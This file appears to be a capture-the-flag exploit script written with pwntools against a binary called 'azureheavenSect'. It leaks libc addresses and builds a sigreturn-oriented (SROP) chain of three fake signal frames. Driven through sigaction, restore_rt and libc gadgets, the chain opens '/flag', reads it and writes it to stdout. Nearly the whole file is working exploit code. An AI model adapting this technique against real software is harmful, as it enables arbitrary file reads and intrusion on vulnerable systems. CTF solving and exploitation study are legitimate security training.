#!/usr/bin/env python3

from pwn import *

exe = ELF("./handout/azureheavenSect")
libc = ELF("./handout/libc.so.6")
ld = ELF("./handout/ld-linux-x86-64.so.2")

context.binary = exe


def conn():
    if args.LOCAL:
        r = process(
            [ld.path, "--library-path", "./handout", exe.path],
            env={"GLIBC_TUNABLES": "glibc.cpu.hwcaps=SHSTK"},
        )
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote('gg', 6767)

    return r


def main():
    r = conn()
    r.recvline()    
    r.recvline()
    leak = r.recvline().split()
    l1 = int(leak[-2], 16)
    l2 = int(leak[-1], 16)
    libc.address = l2 - libc.sym.read
    # print(hex(l1))
    # print(hex(libc.address))
    # jump ig
    frame1_addr = l1 + 0x1000
    frame2_addr = l1 + 0x1800
    frame3_addr = l1 + 0x2000
    frame_stack = l1 + 0xF008
    hl = libc.sym.sigaction + 0x1D9
    restore_rt = libc.sym.sigaction + 0x50
    gs = libc.sym.getppid + 9  

    f1 = SigreturnFrame()
    f1.rip = gs
    f1.rax = 257  
    f1.rdi = -100
    f1.rsi = l1 + 0x300
    f1.rdx = 0
    f1.rbp = frame2_addr

    f2 = SigreturnFrame()
    f2.rip = libc.sym.read
    f2.rdi = 3
    f2.rsi = l1 + 0x700
    f2.rdx = 0x100
    f2.rbp = frame3_addr

    f3 = SigreturnFrame()
    f3.rip = gs
    f3.rax = 1 
    f3.rdi = 1
    f3.rsi = l1 + 0x700
    f3.rdx = 0x100

    for frame in (f1,f2,f3):
        frame.rsp = frame_stack

    

    pl = flat(
        {
            0x0000: flat(libc.sym.sigaction,11, 1),
            0x0100: p64(hl),
            0x0188: p64(0x40000000),
            0x0300: ("/flag").encode()+b"\x00",
            0x1000: flat(frame2_addr,restore_rt,bytes(f1)),
            0x1800: flat(frame3_addr,restore_rt,bytes(f2)),
            0x2000: flat(0,restore_rt,bytes(f3)),
            0x10000: flat(libc.sym.__pthread_cleanup_routine,b'A'*8,frame1_addr),
        },
        filler=b"\x00",
        length=0x10018,
    )

    r.send(pl)
    r.interactive()


if __name__ == "__main__":
    main()
